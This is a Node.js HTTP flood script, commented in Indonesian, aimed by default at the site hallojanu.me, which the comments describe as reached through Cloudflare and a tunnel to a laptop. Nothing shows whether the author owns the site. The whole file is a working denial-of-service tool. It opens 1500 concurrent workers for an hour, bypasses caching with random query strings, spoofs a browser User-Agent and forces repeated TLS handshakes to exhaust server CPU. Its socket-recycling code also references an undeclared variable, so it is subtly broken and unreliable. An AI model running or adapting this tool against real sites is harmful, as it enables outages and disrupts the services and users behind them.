#!/usr/bin/env node
// RPS flood ke hallojanu.me (lewat Cloudflare -> tunnel -> laptop)
// usage: node flood.mjs [url] [-c concurrency] [-z duration-seconds] [--no-keepalive]
// default: https://hallojanu.me/ -c 1500 -z 3600 (keep-alive + periodic TLS churn)
import https from 'node:https';
import http from 'node:http';
import { URL } from 'node:url';

const args = process.argv.slice(2);
let url = 'https://hallojanu.me/';
let conc = 1500;
let dur = 3600;
let keepalive = true;

for (let i = 0; i < args.length; i++) {
  const a = args[i];
  if (a === '-c') conc = parseInt(args[++i], 10);
  else if (a === '-z') dur = parseInt(args[++i], 10);
  else if (a === '--no-keepalive') keepalive = false;
  else if (!a.startsWith('-')) url = a;
}

const target = new URL(url);
const mod = target.protocol === 'http:' ? http : https;
const t0 = Date.now();
const deadline = t0 + dur * 1000;

let ok = 0, err = 0, bytes = 0;

setInterval(() => {
  const s = (Date.now() - t0) / 1000;
  console.log(`[${s.toFixed(0).padStart(5)}s] total=${ok + err} rps=${(ok / s).toFixed(0)} ok=${ok} err=${err} mb=${(bytes / 1048576).toFixed(1)}`);
}, 5000).unref();

const agentCount = Math.max(4, Math.ceil(conc / 100));
const agents = Array.from({ length: agentCount }, () =>
  new mod.Agent({
    keepAlive: keepalive,
    maxSockets: Math.ceil(conc / agentCount) + 4,
    maxFreeSockets: Math.ceil(conc / agentCount),
    timeout: 60000,
  })
);

function bust(u) {
  // random query string = cache-bust, paksa origin diproses semua
  u.search = '?x=' + Date.now().toString(36) + Math.random().toString(36).slice(2, 10);
  return u;
}

function one(agent) {
  return new Promise((resolve) => {
    const u = bust(new URL(target));
    const req = mod.request(
      u,
      {
        agent,
        headers: {
          'User-Agent': 'Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/131.0.0.0 Safari/537.36',
          Accept: '*/*',
          'Accept-Encoding': 'identity',
          Connection: keepalive ? 'keep-alive' : 'close',
        },
      },
      (res) => {
        res.on('data', (c) => { bytes += c.length; });
        res.on('end', () => { ok++; resolve(); });
        res.on('error', () => { ok++; resolve(); });
      }
    );
    req.on('error', () => { err++; req.destroy(); resolve(); });
    req.end();
  });
}

async function worker(id) {
  let n = 0;
  while (Date.now() < deadline) {
    const agent = agents[id % agents.length];
    await one(agent);
    // recycle socket tiap 150 request = paksa TLS handshake baru (beban CPU origin/edge)
    if (++n % 150 === 0) {
      agent.destroy();
      agents[id % agents.length] = new mod.Agent({
        keepAlive,
        maxSockets: Math.ceil(conc / agentCount) + 4,
        maxFreeSockets: Math.ceil(conc / agentCount),
        timeout: 60000,
      });
    }
  }
}

console.log(`flood ${url} conc=${conc} dur=${dur}s keepalive=${keepalive}`);
const workers = [];
for (let i = 0; i < conc; i++) workers.push(worker(i));
await Promise.allSettled(workers);
console.log(`done: ok=${ok} err=${err}`);